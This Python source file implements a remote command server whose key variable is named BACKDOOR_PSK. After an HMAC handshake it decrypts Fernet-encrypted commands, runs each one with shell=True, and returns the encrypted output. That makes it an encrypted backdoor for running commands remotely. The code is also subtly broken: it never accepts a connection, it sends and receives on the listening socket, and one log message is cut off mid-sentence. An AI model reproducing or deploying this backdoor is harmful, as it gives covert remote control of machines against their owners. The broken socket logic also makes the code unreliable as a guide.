import base64
import hashlib
import hmac
import os
import secrets
import socket
import struct
import subprocess

from cryptography.fernet import Fernet, InvalidToken

#Configure the server.
CLIENT_HOST = "0.0.0.0"
CLIENT_PORT = 12345
PSK_ENV_VAR = "BACKDOOR_PSK"
NONCE_SIZE = 32
AUTH_TAG_SIZE = hashlib.sha256().digest_size
AUTH_TIMEOUT_SECONDS = 10
MAX_ENCRYPTED_MESSAGE_SIZE = 4096


def load_psk() -> bytes:
    """Load the pre-shared key without storing it in source control."""
    psk = os.environ.get(PSK_ENV_VAR)
    if not psk:
        raise RuntimeError(f"Set the {PSK_ENV_VAR} environment variable before starting the server.")
    if len(psk) < 16:
        raise RuntimeError(f"{PSK_ENV_VAR} must contain at least 16 characters.")
    return psk.encode("utf-8")


def fernet_from_psk(psk: bytes) -> Fernet:
    """Derive Fernet's required URL-safe key format from the shared PSK."""
    key = base64.urlsafe_b64encode(hashlib.sha256(psk).digest())
    return Fernet(key)


def recv_exact(sock: socket.socket, size: int) -> bytes:
    """Receive exactly size bytes or fail if the peer disconnects."""
    received = bytearray()
    while len(received) < size:
        chunk = sock.recv(size - len(received))
        if not chunk:
            raise ConnectionError("Client disconnected during authentication.")
        received.extend(chunk)
    return bytes(received)


def main() -> None:
    try:
        psk = load_psk()
    except RuntimeError as error:
        raise SystemExit(error) from error
    fernet = fernet_from_psk(psk)

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as server_socket:
        server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server_socket.bind((CLIENT_HOST, CLIENT_PORT))
        server_socket.listen()
        print(f"Server listening on {CLIENT_HOST}:{CLIENT_PORT}...")

        while True:

            with server_socket:
                server_socket.settimeout(AUTH_TIMEOUT_SECONDS)
                try:
                    # A fresh nonce prevents replay of a captured authentication value.
                    nonce = secrets.token_bytes(NONCE_SIZE)
                    server_socket.sendall(nonce)
                    received_tag = recv_exact(server_socket, AUTH_TAG_SIZE)
                    expected_tag = hmac.new(psk, nonce, hashlib.sha256).digest()

                    if not hmac.compare_digest(received_tag, expected_tag):
                        server_socket.sendall(b"NO")
                        print(f"Authentication failed for")
                        continue

                    server_socket.sendall(b"OK")
                    while True:
                        encrypted_command_size = struct.unpack("!I", recv_exact(server_socket, 4))[0]
                        if encrypted_command_size > MAX_ENCRYPTED_MESSAGE_SIZE:
                            raise ValueError("Encrypted command exceeds the size limit.")

                        encrypted_command = recv_exact(server_socket, encrypted_command_size)
                        command = fernet.decrypt(encrypted_command).decode("utf-8")

                        if not command:
                            break

                        output = subprocess.run(command, shell=True, capture_output=True, text=True)

                        encrypted_stdout = fernet.encrypt(output.stdout.encode("utf-8"))
                        server_socket.sendall(struct.pack("!I", len(encrypted_stdout)) + encrypted_stdout)

                        encrypted_stderr = fernet.encrypt(output.stderr.encode("utf-8"))
                        server_socket.sendall(struct.pack("!I", len(encrypted_stderr)) + encrypted_stderr)

                except InvalidToken:
                    print("Encrypted message could not be verified or decrypted.")
                except (ConnectionError, OSError, UnicodeDecodeError, ValueError) as error:
                    print(f"Connection with client ended: {error}")


if __name__ == "__main__":
    main()
